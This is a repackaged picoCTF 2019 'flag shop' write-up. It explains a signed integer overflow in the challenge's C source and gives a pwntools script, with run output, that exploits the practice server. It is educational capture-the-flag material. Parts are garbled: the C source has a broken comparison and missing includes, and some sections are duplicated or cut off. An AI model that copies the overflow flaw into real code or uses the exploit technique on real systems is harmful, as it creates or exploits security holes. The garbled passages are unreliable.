# flag shop

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2088541F0E3BC91C`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2019/General_Skills/flag_shop.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2019/General_Skills/flag_shop.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/49

## Concept

Challenge link: https://learn.cylabacademy.org/library/49

## Objective

Reproduce the documented solution for flag shop and recover the flag.

## Prerequisites

- Let's start by checking the C source code. Here we should note that the account_balance variable is a signed integer rather than an unsigned one. (int account_balance = 1100;) This means it stores both positive and negative numbers in two's complement format. We can exploit this fact by wrapping around the value by doing an expensive purchase. The value needs to be larger than 231 - 1 for a 32-bit

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Analyse the setup
- Write a python script
- Get the flag

## Tools

netcat, python, pwntools, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/49

**Expected:** Level: Medium
Tags: picoCTF 2019, General Skills
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: DANNY

Description:
There's a flag shop selling stuff, can you buy a flag? Source. 

Connect with nc jupiter.challenges.picoctf.org 4906.

Hints:
1. Two's compliment can do some weird things when numbers get really big!

### analysis: Analyse the setup

Let's start by checking the C source code. Here we should note that the account_balance variable is a signed integer rather than an unsigned one. (int account_balance = 1100;) This means it stores both positive and negative numbers in two's complement format. We can exploit this fact by wrapping around the value by doing an expensive purchase. The value needs to be larger than 231 - 1 for a 32-bit integer. Each Defintely not the flag flag costs 900 and the 1337 Flag costs 100000. Our start balan

```c
#include 
#include 
int main()
{
    setbuf(stdout, NULL);
    int con;
    con = 0;
    int account_balance = 1100;
    while(con == 0){
        
        printf("Welcome to the flag exchange\n");
        printf("We sell flags\n");

        printf("\n1. Check Account Balance\n");
        printf("\n2. Buy Flags\n");
        printf("\n3. Exit\n");
        int menu;
        printf("\n Enter a menu selection\n");
        fflush(stdin);
        scanf("%d", &menu);
        if(menu == 1){
            printf("\n\n\n Balance: %d \n\n\n", account_balance);
        }
        else if(menu == 2){
            printf("Currently for sale\n");
            printf("1. Defintely not the flag Flag\n");
            printf("2. 1337 Flag\n");
            int auction_choice;
            fflush(stdin);
            scanf("%d", &auction_choice);
            if(auction_choice == 1){
                printf("These knockoff Flags cost 900 each, enter desired quantity\n");
                
                int number_flags = 0;
                fflush(stdin);
                scanf("%d", &number_flags);
                if(number_flags > 0){
                    int total_cost = 0;
                    total_cost = 900*number_flags;
                    printf("\nThe final cost is: %d\n", total_cost);
                    if(total_cost  100000){
                        FILE *f = fopen("flag.txt", "r");
                        if(f == NULL){

                            printf("flag not found: please run this on the server\n");
                            exit(0);
                        }
                        char buf[64];
                        fgets(buf, 63, f);
                        printf("YOUR FLAG IS: %s\n", buf);
                        }
                    
                    else{
                        printf("\nNot enough funds for transaction\n\n\n");
                    }}
            }
        }
        else{
            con = 1;
        }
    }
    return 0;
}
```

### analysis: Write a python script

We can use pwntools to automate this with a Python script.

```python
#!/usr/bin/python

from pwn import *

SERVER = 'jupiter.challenges.picoctf.org'
PORT = 4906

# Set output level (critical, error, warning, info (default), debug)
context.log_level = "info"

io = remote(SERVER, PORT)
# Buy a lot of 'Defintely not the flag' Flags
amount = (2**31 - 1 - 1100 + 100000) // 900
log.info(f"Buying {amount} Defintely not the flag Flags")
io.sendlineafter(b" Enter a menu selection\n", b"2")
io.sendlineafter(b"2. 1337 Flag\n", b"1")
io.sendlineafter(b"These knockoff Flags cost 900 each, enter desired quantity\n", str(amount).encode('ascii'))

# Buy the 1337 flag
log.info(f"Buying 1 1337 Flag")
io.sendlineafter(b" Enter a menu selection\n", b"2")
io.sendlineafter(b"2. 1337 Flag\n", b"2")
io.sendlineafter(b"Enter 1 to buy one", b"1")

# Get the flag
flag = io.recvlineS().strip()
print(flag)
io.close()
```

### flag_recovery: Get the flag

Then we run the script to get the flag. For additional information, please see the references below.

**Expected:** ┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2019/General_Skills/Flag_shop]
└─$ ~/python_venvs/pwntools/bin/python get_flag.py
[+] Opening connection to jupiter.challenges.picoctf.org on port 4906: Done
[*] Buying 2386202 Defintely not the flag Flags
[*] Buying 1 1337 Flag
YOUR FLAG IS: <REDACTED_FLAG>
[*] Closed connection to jupiter.challenges.picoctf.org port 4906

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2019/General_Skills/flag_shop.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2019/General_Skills/flag_shop.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
